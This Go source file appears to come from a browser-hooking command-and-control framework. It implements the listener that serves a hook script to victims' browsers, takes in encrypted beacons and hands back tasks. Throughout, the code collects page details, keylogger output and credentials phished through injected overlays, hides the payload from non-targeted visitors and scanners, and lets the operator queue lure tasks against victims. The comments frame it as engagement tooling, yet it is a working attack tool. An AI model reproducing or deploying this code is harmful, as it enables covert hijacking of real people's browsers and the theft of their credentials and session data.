package browserhook

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"sort"
	"strings"
	"sync"
	"time"
)

// Listener is the victim-facing server. It serves EXACTLY two endpoints — the
// hook payload and the beacon — and nothing else.
//
// That is a security property, not a simplification. The operator console is a
// separate, loopback-bound mux with Ed25519-signed commands and an encrypted
// store; a victim's browser, and anyone who finds this listener by scanning,
// must never reach it. Mounting the hook under the console mux (which is how
// pkg/tlsview's viewer is reached — see controller/intercept.go) would do exactly
// that. TestListenerServesOnlyHookEndpoints enforces the boundary.
type Listener struct {
	sealer *Sealer
	paths  Paths
	opts   Options

	srv  *http.Server
	ln   net.Listener
	addr string

	mu       sync.Mutex
	sessions map[string]*Session
	// events is a bounded ring of activity lines. Bounded because a chatty keylogger
	// on a long engagement would grow it without limit, and the feed is something an
	// operator reads NOW — the audit log is the durable record.
	events []Event
	// seenSeq drops replayed/duplicated beacons per session. In lots mode the
	// browser cannot see its own response, so it retries and duplicates ARE
	// expected — dropping them here is what makes that transport usable.
	seenSeq map[string]int

	hookJS  string
	base    string
	overlay OverlayRenderer
	// target is the watering-hole gate: who gets the payload at all. See target.go for
	// why the decision is made HERE rather than inside the payload.
	target targeting
	onLoot func(*Session, []Result)
}

// NewListener builds a listener. It refuses to exist without a PSK: an unsealed
// hook channel would put a victim's cookies and DOM on the wire in cleartext.
func NewListener(psk string, o Options) (*Listener, error) {
	s, err := NewSealer(psk)
	if err != nil {
		return nil, err
	}
	o = o.withDefaults()
	o.KeyHex = s.KeyHex()
	if !o.NoAutoCapture {
		o.AutoCapture = true
	}
	if o.MarkerOpen == "" {
		o.MarkerOpen, o.MarkerClose = markerFor(psk)
	}
	l := &Listener{
		sealer:   s,
		paths:    PathsFor(psk),
		opts:     o,
		sessions: map[string]*Session{},
		seenSeq:  map[string]int{},
	}
	return l, nil
}

// Paths exposes the derived endpoints so the operator can be told the hook URL.
func (l *Listener) Paths() Paths { return l.paths }

// Beacon reports the configured beacon period and jitter. The console needs it to say how
// long a task can take: every wait here has a KNOWN upper bound, and a progress indicator
// that cannot name it would imply "any moment now".
func (l *Listener) Beacon() (intervalMS, jitterPct int) {
	return l.opts.IntervalMS, l.opts.JitterPct
}

// Addr is the bound address, empty until Start.
func (l *Listener) Addr() string { return l.addr }

// OnLoot registers a callback fired for every batch of results — used to push
// into the engagement store and the audit log without this package importing them.
func (l *Listener) OnLoot(f func(*Session, []Result)) { l.onLoot = f }

// Mux builds the victim-facing routes. Exported so a test can exercise them
// without binding a port.
func (l *Listener) Mux() *http.ServeMux {
	mux := http.NewServeMux()
	mux.HandleFunc(l.paths.Hook, l.handleHook)
	mux.HandleFunc(l.paths.Beacon, l.handleBeacon)
	return mux
}

// Start binds addr and serves. The caller chooses the bind address explicitly:
// there is no default, because a hook listener that silently binds 0.0.0.0 is a
// mistake waiting to happen.
func (l *Listener) Start(addr string, hookBaseURL string) error {
	if addr == "" {
		return errors.New("browserhook: no listen address (give host:port explicitly)")
	}
	// Bind BEFORE rendering the payload. With a requested port of 0 the OS picks
	// one, so a beacon URL built from the REQUESTED address would send the hook to
	// port 0 — it would be served correctly and never call back, which is the
	// quietest possible failure.
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		return err
	}
	l.ln = ln
	l.addr = ln.Addr().String()

	// Keep the RESOLVED base: the operator is shown these URLs and will copy them,
	// so printing the requested ":0" would hand them a dead link even though the
	// payload itself is correct. Same class of bug as the callback URL, one layer up.
	l.base = strings.TrimRight(resolveBase(hookBaseURL, l.addr), "/")
	o := l.opts
	if o.BeaconURL == "" {
		o.BeaconURL = l.base + l.paths.Beacon
	}
	if o.HookURL == "" {
		o.HookURL = l.base + l.paths.Hook
	}
	js, err := HookJS(o)
	if err != nil {
		ln.Close()
		return err
	}
	l.hookJS = js
	l.srv = &http.Server{
		Handler:           l.Mux(),
		ReadHeaderTimeout: 10 * time.Second,
	}
	go func() { _ = l.srv.Serve(ln) }()
	return nil
}

// resolveBase fills in the port the listener actually bound when the operator
// asked for an ephemeral one. An explicit base URL (a redirector in front) is
// returned untouched unless it carries the placeholder port.
func resolveBase(base, boundAddr string) string {
	if base == "" {
		return "http://" + boundAddr
	}
	u, err := url.Parse(base)
	if err != nil || u.Host == "" {
		return base
	}
	if u.Port() != "0" {
		return base
	}
	_, port, err := net.SplitHostPort(boundAddr)
	if err != nil {
		return base
	}
	u.Host = net.JoinHostPort(u.Hostname(), port)
	return u.String()
}

func (l *Listener) Stop(ctx context.Context) error {
	if l.srv == nil {
		return nil
	}
	return l.srv.Shutdown(ctx)
}

// HookJS returns the payload as served, for the operator to inspect or host
// elsewhere.
func (l *Listener) HookJS() string { return l.hookJS }

// BaseURL is the public base the hook actually calls back to, with an ephemeral
// port resolved. Empty before Start.
func (l *Listener) BaseURL() string { return l.base }

// HookURL and BeaconURL are what the operator copies.
func (l *Listener) HookURL() string   { return l.base + l.paths.Hook }
func (l *Listener) BeaconURL() string { return l.base + l.paths.Beacon }

// ── victim-facing handlers ───────────────────────────────────────────────────

func (l *Listener) handleHook(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		http.Error(w, "", http.StatusMethodNotAllowed)
		return
	}
	w.Header().Set("Content-Type", "application/javascript; charset=utf-8")
	// no-store so a proxy cache does not keep the payload around after the
	// engagement, and so a rotated hook takes effect immediately.
	w.Header().Set("Cache-Control", "no-store")
	// The hook is fetched cross-origin from the victim's page; without this the
	// browser still executes it (scripts are not CORS-gated) but a fetch()-based
	// loader would fail.
	w.Header().Set("Access-Control-Allow-Origin", "*")

	// The gate. A refused visitor gets an EMPTY script with the same status and the same
	// headers as an armed one: to the browser it is a feature-flagged asset that happens
	// to be empty, which is what a great many real scripts are. The reason is recorded on
	// the operator's side only.
	l.target.mu.Lock()
	gate, set := l.target.t, l.target.set
	l.target.mu.Unlock()
	if set {
		ok, why := gate.Match(r, l.hookedCount())
		l.target.mu.Lock()
		if ok {
			l.target.stats.Served++
		} else {
			l.target.stats.Gated++
			if l.target.stats.Why == nil {
				l.target.stats.Why = map[string]int{}
			}
			l.target.stats.Why[why]++
		}
		l.target.mu.Unlock()
		if !ok {
			// Logged so the funnel is readable in the activity feed too: "nobody visited"
			// and "everybody was filtered out" are opposite problems.
			l.logEvent("", "gated", "hook withheld from "+clientIP(r)+": "+why)
			return
		}
	} else {
		l.target.mu.Lock()
		l.target.stats.Served++
		l.target.mu.Unlock()
	}
	io.WriteString(w, l.hookJS)
}

// hookedCount is the number of distinct browsers that have registered. Used by the --max
// blast-radius limit, which counts HOOKS rather than payload fetches: a page reloaded ten
// times by one victim is one hook.
func (l *Listener) hookedCount() int {
	l.mu.Lock()
	defer l.mu.Unlock()
	return len(l.sessions)
}

// handleBeacon takes one sealed envelope up and hands sealed tasks back.
//
// THE BEACON RESPONSE NEEDS CORS, and this was wrong until a real browser said so.
// The `xhr` transport is bidirectional over ONE request: results go up in the body
// and tasks come back in the response. A cross-origin fetch whose response carries
// no Access-Control-Allow-Origin still SENDS — so the session registered, and the
// handler drained its task queue — but the page cannot READ the reply, so the hook
// never saw a task and never produced a result. From the operator's side: a browser
// that was alive, beaconing, with "0 queued · 0 result(s)" forever.
//
// node does not enforce CORS, so the node end-to-end tests passed throughout. That
// is exactly the gap the E2E log had listed as unverified, and it is why this test
// exists.
//
// `*` is safe here in the one sense that matters: the body is sealed, so a page that
// reads it learns nothing it could not also learn by fetching the payload, which
// carries the key anyway.
func (l *Listener) handleBeacon(w http.ResponseWriter, r *http.Request) {
	// Set before any return path, including the silent ones.
	w.Header().Set("Access-Control-Allow-Origin", "*")
	// Always answer 204 on a bad request rather than an error page: this endpoint
	// faces the internet, and a scanner should learn nothing from it.
	deny := func() { w.WriteHeader(http.StatusNoContent) }

	if r.Method == http.MethodOptions {
		// A preflight means the hook was built wrong (text/plain keeps the POST a
		// "simple" request). Answer minimally rather than advertise the endpoint.
		deny()
		return
	}
	if r.Method != http.MethodPost {
		deny()
		return
	}
	body, err := io.ReadAll(io.LimitReader(r.Body, 8<<20))
	if err != nil {
		deny()
		return
	}

	var env beaconEnvelope
	suite, err := l.sealer.OpenJSONSuite(strings.TrimSpace(string(body)), &env)
	if err != nil {
		// Foreign or tampered traffic. Indistinguishable from a scanner, so it is
		// treated the same way.
		deny()
		return
	}
	if env.ID == "" {
		deny()
		return
	}

	sess, isNew := l.touch(env.ID, env, clientIP(r), suite)

	// Replay / duplicate suppression. lots mode cannot acknowledge, so the hook
	// retries and the same sequence arrives twice; the results are dropped, but the
	// liveness update above is kept.
	l.mu.Lock()
	dup := env.Seq != 0 && env.Seq <= l.seenSeq[env.ID]
	if !dup && env.Seq != 0 {
		l.seenSeq[env.ID] = env.Seq
	}
	l.mu.Unlock()

	if isNew {
		l.logEvent(sess.ID, "hooked", "new browser hooked from "+sess.RemoteIP+
			" ("+sess.Describe()+", "+suite.String()+")")
	}
	if !dup && len(env.R) > 0 {
		sess.addResults(env.R)
		for _, r := range env.R {
			if r.Err != "" {
				l.logEvent(sess.ID, "error", "task "+r.Module+" failed: "+r.Err)
			} else if r.Module == "creds" {
				l.logEvent(sess.ID, "creds", "CREDENTIALS captured from an overlay")
			} else {
				l.logEvent(sess.ID, "result", "task "+r.Module+" returned "+itoaB(len(r.Data))+" bytes")
			}
		}
		if l.onLoot != nil {
			l.onLoot(sess, env.R)
		}
	}

	tasks := sess.drainTasks()
	if len(tasks) == 0 {
		w.WriteHeader(http.StatusNoContent)
		return
	}
	// Reply under the suite this browser speaks, not ours.
	tok, err := l.sealer.SealWithJSON(sess.suiteOf(), map[string]any{"t": tasks})
	if err != nil {
		// Put the tasks back rather than losing them.
		for _, t := range tasks {
			sess.mu.Lock()
			sess.pending = append(sess.pending, t)
			sess.mu.Unlock()
		}
		deny()
		return
	}
	w.Header().Set("Content-Type", "text/plain; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	io.WriteString(w, tok)
}

// beaconEnvelope is what the hook posts. Named rather than inline because touch()
// needs the same shape, and an anonymous struct had to be repeated verbatim in both
// places — which is exactly how two copies drift.
type beaconEnvelope struct {
	ID       string   `json:"id"`
	Origin   string   `json:"origin"`
	URL      string   `json:"url"`
	Referrer string   `json:"referrer"`
	UA       string   `json:"ua"`
	Title    string   `json:"title"`
	Lang     string   `json:"lang"`
	Platform string   `json:"platform"`
	Screen   string   `json:"screen"`
	Cookies  int      `json:"cookies"`
	Seq      int      `json:"seq"`
	R        []Result `json:"r"`
}

func (l *Listener) touch(id string, env beaconEnvelope, ip string, suite Suite) (*Session, bool) {
	l.mu.Lock()
	defer l.mu.Unlock()
	s, ok := l.sessions[id]
	if !ok {
		s = &Session{ID: id, FirstSeen: time.Now()}
		l.sessions[id] = s
	}
	s.mu.Lock()
	s.Origin, s.URL, s.Referrer, s.UserAgent, s.RemoteIP = env.Origin, env.URL, env.Referrer, env.UA, ip
	s.Title, s.Lang, s.Platform, s.Screen, s.CookieCount = env.Title, env.Lang, env.Platform, env.Screen, env.Cookies
	s.Suite = suite
	s.LastSeen = time.Now()
	s.mu.Unlock()
	return s, !ok
}

func clientIP(r *http.Request) string {
	// X-Forwarded-For is trusted only as a hint and is labelled as such in the
	// readout: a victim-facing listener is normally behind a redirector, and the
	// header is attacker-controllable in general.
	if f := r.Header.Get("X-Forwarded-For"); f != "" {
		return strings.TrimSpace(strings.Split(f, ",")[0]) + " (via XFF)"
	}
	h, _, err := net.SplitHostPort(r.RemoteAddr)
	if err != nil {
		return r.RemoteAddr
	}
	return h
}

// ── operator-facing surface ──────────────────────────────────────────────────

// SessionView is a SNAPSHOT of one hooked browser, taken under that session's
// lock. It exists because the previous Sessions() handed out live *Session
// pointers whose fields a beacon keeps rewriting: every caller that then read
// s.Origin or s.LastSeen was racing the listener, and could not even fix it,
// because the mutex guarding those fields is unexported. A value type makes the
// safe thing the only thing the compiler allows.
//
// It carries the derived counts too, taken in the SAME critical section, so a
// view is internally consistent rather than three reads of a moving target.
type SessionView struct {
	ID        string `json:"id"`
	Origin    string `json:"origin"`
	URL       string `json:"url"`
	Referrer  string `json:"referrer,omitempty"`
	UserAgent string `json:"ua"`
	RemoteIP  string `json:"ip"`

	Title       string    `json:"title,omitempty"`
	Lang        string    `json:"lang,omitempty"`
	Platform    string    `json:"platform,omitempty"`
	Screen      string    `json:"screen,omitempty"`
	CookieCount int       `json:"cookies"`
	FirstSeen   time.Time `json:"first_seen"`
	LastSeen    time.Time `json:"last_seen"`
	Suite       Suite     `json:"suite"`

	// Pending is the queue depth; Results and Creds are copies of the result
	// slice (and the credential subset of it). The Result values share their
	// Data bytes with the session, which is safe because a result is never
	// modified after it is appended.
	Pending int      `json:"pending"`
	Results []Result `json:"results,omitempty"`
	Creds   []Result `json:"creds,omitempty"`
}

// Alive reports whether this snapshot was fresh within ttl. Computed from the
// copy, so it cannot disagree with the LastSeen shown beside it.
func (v SessionView) Alive(ttl time.Duration) bool { return time.Since(v.LastSeen) < ttl }

// Describe names the browser and OS behind this snapshot's User-Agent.
func (v SessionView) Describe() string { return describeUA(v.UserAgent) }

// view copies everything a reader needs out of a session, under its lock.
func (s *Session) view() SessionView {
	s.mu.Lock()
	defer s.mu.Unlock()
	v := SessionView{
		ID: s.ID, Origin: s.Origin, URL: s.URL, Referrer: s.Referrer,
		UserAgent: s.UserAgent, RemoteIP: s.RemoteIP,
		Title: s.Title, Lang: s.Lang, Platform: s.Platform, Screen: s.Screen,
		CookieCount: s.CookieCount, FirstSeen: s.FirstSeen, LastSeen: s.LastSeen,
		Suite:   s.Suite,
		Pending: len(s.pending),
		Results: append([]Result(nil), s.results...),
	}
	for _, r := range s.results {
		if r.Module == "creds" && r.Err == "" {
			v.Creds = append(v.Creds, r)
		}
	}
	return v
}

// Sessions returns a snapshot of every hooked browser, most recently seen
// first. Snapshots, not pointers: see SessionView. Use Session(id) when the
// intent is to CHANGE a session (queue a task), so that a write can never
// silently land on a copy.
func (l *Listener) Sessions() []SessionView {
	l.mu.Lock()
	live := make([]*Session, 0, len(l.sessions))
	for _, s := range l.sessions {
		live = append(live, s)
	}
	l.mu.Unlock()

	out := make([]SessionView, 0, len(live))
	for _, s := range live {
		out = append(out, s.view())
	}
	sort.Slice(out, func(i, j int) bool { return out[i].LastSeen.After(out[j].LastSeen) })
	return out
}

// Session resolves a full or partial session id, the way `use` resolves a peer.
func (l *Listener) Session(idOrPrefix string) (*Session, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	var hit []*Session
	for id, s := range l.sessions {
		if strings.HasPrefix(id, idOrPrefix) {
			hit = append(hit, s)
		}
	}
	switch len(hit) {
	case 0:
		return nil, fmt.Errorf("browserhook: no hooked browser matches %q", idOrPrefix)
	case 1:
		return hit[0], nil
	default:
		return nil, fmt.Errorf("browserhook: %q matches %d hooked browsers — be more specific", idOrPrefix, len(hit))
	}
}

// OverlayRenderer turns an overlay spec ("<skin>[:<preset>[:<locale>]]") into markup.
// Injected rather than imported: pkg/webweapon is the operator-side lure builder and
// this package must stay out of the rascal's dependency graph — wiring it directly would
// drag 29 skins and 8 locales along with it.
type OverlayRenderer func(spec string) (string, error)

// SetOverlayRenderer installs it. Without one, `overlay` is refused with a message that
// says so rather than sending an empty task the hook would mount as a blank modal.
func (l *Listener) SetOverlayRenderer(f OverlayRenderer) { l.overlay = f }

// Forget drops a hooked browser from the roster. It does NOT reach the browser — the
// hook keeps beaconing and will simply re-register on its next beat, which is honest:
// there is no remote kill, only a local eviction. Use it to clear a stale row.
func (l *Listener) Forget(idOrPrefix string) (string, error) {
	s, err := l.Session(idOrPrefix)
	if err != nil {
		return "", err
	}
	l.mu.Lock()
	delete(l.sessions, s.ID)
	delete(l.seenSeq, s.ID)
	l.mu.Unlock()
	l.logEvent(s.ID, "task", "evicted from the roster (the hook will re-register on its next beacon)")
	return s.ID, nil
}

// Task queues a module for a session. An unknown module is refused here rather
// than in the page, where the operator would wait a beacon interval to find out.
func (l *Listener) Task(idOrPrefix, module, arg string) (Task, error) {
	known := false
	for _, m := range Modules() {
		if m.Name == module {
			known = true
		}
	}
	if !known {
		return Task{}, fmt.Errorf("browserhook: unknown module %q", module)
	}
	s, err := l.Session(idOrPrefix)
	if err != nil {
		return Task{}, err
	}
	// `overlay` carries its rendered markup rather than a skin name: rendering belongs on
	// the operator side, where the lure builder already lives, and the hook stays free of
	// a template engine.
	payload := ""
	if module == "overlay" {
		if l.overlay == nil {
			return Task{}, fmt.Errorf("browserhook: no overlay renderer installed")
		}
		html, rerr := l.overlay(arg)
		if rerr != nil {
			return Task{}, rerr
		}
		if html == "" {
			return Task{}, fmt.Errorf("browserhook: the overlay renderer returned nothing for %q", arg)
		}
		payload = html
	}
	tk := s.enqueueWith(module, arg, payload)
	detail := module
	if arg != "" {
		detail += " (" + arg + ")"
	}
	l.logEvent(s.ID, "task", "dispatched "+detail+" as "+tk.ID)
	return tk, nil
}

// logEvent appends to the activity feed, oldest trimmed first.
func (l *Listener) logEvent(session, kind, text string) {
	l.mu.Lock()
	defer l.mu.Unlock()
	l.events = append(l.events, Event{At: time.Now(), Session: session, Kind: kind, Text: text})
	const maxEvents = 300
	if len(l.events) > maxEvents {
		l.events = l.events[len(l.events)-maxEvents:]
	}
}

// Events returns the activity feed, oldest first, with ages filled in.
func (l *Listener) Events() []Event {
	l.mu.Lock()
	defer l.mu.Unlock()
	out := make([]Event, len(l.events))
	for i, e := range l.events {
		e.AgoMS = time.Since(e.At).Milliseconds()
		out[i] = e
	}
	return out
}

// ClearEvents empties the feed, for the card's Clear control.
func (l *Listener) ClearEvents() {
	l.mu.Lock()
	defer l.mu.Unlock()
	l.events = nil
}

func itoaB(n int) string {
	if n == 0 {
		return "0"
	}
	var b [20]byte
	i := len(b)
	for n > 0 {
		i--
		b[i] = byte('0' + n%10)
		n /= 10
	}
	return string(b[i:])
}

// TaskBlob renders the sealed task blob for the LoTS transport, bracketed with the
// PSK-derived markers, for the operator to publish on the trusted host. Returns
// an empty string when nothing is queued.
func (l *Listener) TaskBlob(idOrPrefix string) (string, error) {
	s, err := l.Session(idOrPrefix)
	if err != nil {
		return "", err
	}
	tasks := s.drainTasks()
	if len(tasks) == 0 {
		return "", nil
	}
	tok, err := l.sealer.SealWithJSON(s.suiteOf(), map[string]any{"t": tasks})
	if err != nil {
		return "", err
	}
	return l.opts.MarkerOpen + tok + l.opts.MarkerClose, nil
}

// LootJSON renders a session's loot for the console / report.
func (l *Listener) LootJSON(idOrPrefix string) ([]byte, error) {
	s, err := l.Session(idOrPrefix)
	if err != nil {
		return nil, err
	}
	return json.MarshalIndent(s.Results(), "", "  ")
}

// ForceSessionForTest registers a session without a beacon, so the activity feed and
// the task path can be exercised from another package without running a hook.
func (l *Listener) ForceSessionForTest(id string) *Session {
	l.mu.Lock()
	defer l.mu.Unlock()
	s := &Session{ID: id, FirstSeen: time.Now(), LastSeen: time.Now(), Suite: SuiteAESGCM}
	l.sessions[id] = s
	return s
}
